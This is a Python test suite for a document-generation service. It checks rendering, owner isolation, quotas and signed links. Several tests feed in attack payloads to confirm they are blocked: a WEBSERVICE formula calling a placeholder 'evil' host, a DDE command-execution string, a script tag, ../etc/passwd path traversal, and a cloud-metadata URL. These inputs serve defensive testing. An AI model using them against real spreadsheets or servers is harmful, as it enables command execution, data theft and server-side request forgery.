import base64, io, time
import pytest
from filestudio.errors import StudioError

MD = """# Rapport trimestriel

Un paragraphe avec **gras**, *italique* et `code`, accents éàç et € ≥.

- point un
- point deux

1. premier
2. second

| Produit | Ventes |
|---|---|
| A | 10 |
| B | 25 |

> citation

```
print("hi")
```

---
"""


def test_pdf_roundtrip(studio):
    r = studio.call("create_document", {"title": "Rapport", "content": MD, "format": "pdf"}, "o")
    assert r["filename"] == "Rapport.pdf" and r["download_url"].startswith("https://x.test/files/")
    out = studio.call("read_file", {"file_id": r["file_id"]}, "o")
    assert out["kind"] == "pdf" and "Rapport trimestriel" in out["text"] and "éàç" in out["text"] and "25" in out["text"]


def test_docx_roundtrip(studio):
    r = studio.call("create_document", {"title": "T", "content": MD, "format": "docx"}, "o")
    out = studio.call("read_file", {"file_id": r["file_id"]}, "o")
    assert out["kind"] == "docx" and "# Rapport trimestriel" in out["text"] and "A | 10" in out["text"] and out["tables"] == 1


def test_html_and_md_escape(studio):
    r = studio.call("create_document", {"content": "# <script>alert(1)</script>\n\ntext", "format": "html"}, "o")
    _, data = studio.store.read(r["file_id"], "o")
    assert b"<script>" not in data and b"&lt;script&gt;" in data
    r = studio.call("create_document", {"title": "A", "content": "x", "format": "md"}, "o")
    assert studio.store.read(r["file_id"], "o")[1].startswith(b"# A")


def test_spreadsheet_formulas(studio):
    r = studio.call("create_spreadsheet", {"sheets": [{"name": "Ventes", "headers": ["a", "b"],
                    "rows": [["x", 1], ["y", 2], ["tot", "=SUM(B2:B3)"]]}]}, "o")
    from openpyxl import load_workbook
    _, data = studio.store.read(r["file_id"], "o")
    ws = load_workbook(io.BytesIO(data))["Ventes"]
    assert ws["B4"].value == "=SUM(B2:B3)" and ws["A1"].font.bold
    with pytest.raises(StudioError):
        studio.call("create_spreadsheet", {"sheets": [{"rows": [['=WEBSERVICE("http://evil")']]}]}, "o")
    with pytest.raises(StudioError):
        studio.call("create_spreadsheet", {"sheets": [{"rows": [["=cmd|' /C calc'!A0 + EXEC(1)"]]}]}, "o")
    r = studio.call("create_spreadsheet", {"sheets": [{"rows": [["=1+1"]]}], "allow_formulas": False}, "o")
    ws = load_workbook(io.BytesIO(studio.store.read(r["file_id"], "o")[1])).active
    assert ws["A1"].value == "'=1+1"


def test_csv_injection(studio):
    r = studio.call("create_spreadsheet", {"format": "csv", "sheets": [{"headers": ["h"], "rows": [["=1+1"], ["-5"], ["ok"]]}]}, "o")
    txt = studio.store.read(r["file_id"], "o")[1].decode("utf-8-sig")
    assert "'=1+1" in txt and "-5" in txt and "'-5" not in txt


def test_pptx_and_chart_embed(studio):
    c = studio.call("create_chart", {"type": "bar", "title": "CA", "labels": ["Q1", "Q2"],
                                      "series": [{"name": "2026", "values": [3, 5]}]}, "o")
    assert studio.store.read(c["file_id"], "o")[1][:4] == b"\x89PNG"
    r = studio.call("create_presentation", {"title": "Deck", "slides": [
        {"title": "S1", "bullets": ["a", "b"], "notes": "note"}, {"title": "S2", "image_file_id": c["file_id"]}]}, "o")
    out = studio.call("read_file", {"file_id": r["file_id"]}, "o")
    assert out["kind"] == "pptx" and out["slides"] == 3 and "Deck" in out["text"] and "[notes] note" in out["text"]
    d = studio.call("create_document", {"content": f"# R\n\n![chart](file:{c['file_id']})", "format": "pdf"}, "o")
    assert d["size_bytes"] > 5000
    d = studio.call("create_document", {"content": f"![chart](file:{c['file_id']})", "format": "docx"}, "o")
    assert d["size_bytes"] > 5000


@pytest.mark.parametrize("kind,args", [("line", {"series": [{"values": [1, 2, 3]}]}), ("hbar", {"series": [{"values": [1, 2]}], "labels": ["a", "b"]}),
                                       ("pie", {"series": [{"values": [1, 2]}], "labels": ["a", "b"]}),
                                       ("scatter", {"series": [{"name": "s", "points": [[1, 2], [2, 3]]}]})])
def test_chart_kinds(studio, kind, args):
    assert studio.call("create_chart", {"type": kind, **args}, "o")["mime"] == "image/png"


def test_chart_bad_data(studio):
    with pytest.raises(StudioError):
        studio.call("create_chart", {"type": "bar", "series": [{"values": ["abc"]}]}, "o")


def test_image_other_owner_blocked(studio):
    c = studio.call("create_chart", {"series": [{"values": [1]}]}, "alice")
    with pytest.raises(StudioError):
        studio.call("create_document", {"content": f"![x](file:{c['file_id']})"}, "bob")


def test_no_remote_images(studio):
    r = studio.call("create_document", {"content": "![x](http://169.254.169.254/a.png)\n\ntexte"}, "o")
    assert r["size_bytes"] > 0  # traité comme du texte, jamais téléchargé


def test_read_base64_and_untrusted_flag(studio):
    r = studio.call("create_document", {"content": "hello", "format": "md"}, "o")
    data = studio.store.read(r["file_id"], "o")[1]
    out = studio.call("read_file", {"content_base64": base64.b64encode(data).decode(), "filename": "a.md"}, "o")
    assert "hello" in out["text"] and "untrusted" in out["warning"]
    with pytest.raises(StudioError):
        studio.call("read_file", {}, "o")
    with pytest.raises(StudioError):
        studio.call("read_file", {"content_base64": base64.b64encode(b"PK\x03\x04junk").decode()}, "o")


def test_owner_isolation_list_delete(studio):
    a = studio.call("create_document", {"content": "a", "format": "md"}, "alice")
    assert studio.call("list_files", {}, "bob")["files"] == []
    with pytest.raises(StudioError):
        studio.call("get_file_link", {"file_id": a["file_id"]}, "bob")
    with pytest.raises(StudioError):
        studio.call("delete_file", {"file_id": a["file_id"]}, "bob")
    assert len(studio.call("list_files", {}, "alice")["files"]) == 1
    studio.call("delete_file", {"file_id": a["file_id"]}, "alice")
    assert studio.call("list_files", {}, "alice")["files"] == []


def test_path_traversal_ids(studio):
    for bad in ("../etc/passwd", "a/b", "", None, "x" * 100):
        with pytest.raises(StudioError):
            studio.store.meta(bad)


def test_filename_sanitized(studio):
    r = studio.call("create_document", {"content": "a", "format": "md", "filename": "../../etc/pass<wd>.exe"}, "o")
    assert r["filename"] == "passwd.md" or "/" not in r["filename"]
    assert "/" not in r["filename"] and ".." not in r["filename"]


def test_expiry_and_cleanup(settings):
    from filestudio.tools import Studio
    settings.ttl_hours = 0
    s = Studio(settings)
    r = s.call("create_document", {"content": "a", "format": "md"}, "o")
    time.sleep(0.05)
    with pytest.raises(StudioError):
        s.store.meta(r["file_id"])
    s.store.cleanup()
    assert not [n for n in __import__("os").listdir(s.store.dir)]


def test_quotas(settings):
    from filestudio.tools import Studio
    settings.max_files_per_owner = 2
    s = Studio(settings)
    s.call("create_document", {"content": "a", "format": "md"}, "o")
    s.call("create_document", {"content": "a", "format": "md"}, "o")
    with pytest.raises(StudioError) as e:
        s.call("create_document", {"content": "a", "format": "md"}, "o")
    assert e.value.code == "quota"
    s.call("create_document", {"content": "a", "format": "md"}, "other")


def test_limits_and_unknown(studio):
    with pytest.raises(StudioError):
        studio.call("create_document", {"content": "a", "format": "exe"}, "o")
    with pytest.raises(StudioError):
        studio.call("create_document", {"content": ""}, "o")
    with pytest.raises(StudioError):
        studio.call("nope", {}, "o")
    with pytest.raises(StudioError):
        studio.call("create_presentation", {"slides": []}, "o")
    with pytest.raises(StudioError):
        studio.call("create_spreadsheet", {"sheets": [{"rows": ["notalist"]}]}, "o")


def test_signed_links(studio):
    r = studio.call("create_document", {"content": "a", "format": "md"}, "o")
    m = studio.store.meta(r["file_id"])
    sig = studio.store.sign(m["id"], m["expires"])
    assert studio.store.verify(m["id"], int(m["expires"]), sig)
    assert not studio.store.verify(m["id"], int(m["expires"]), "0" * 32)
    assert not studio.store.verify(m["id"], int(m["expires"]) + 5, sig)
    assert not studio.store.verify(m["id"], int(time.time()) - 5, studio.store.sign(m["id"], int(time.time()) - 5))
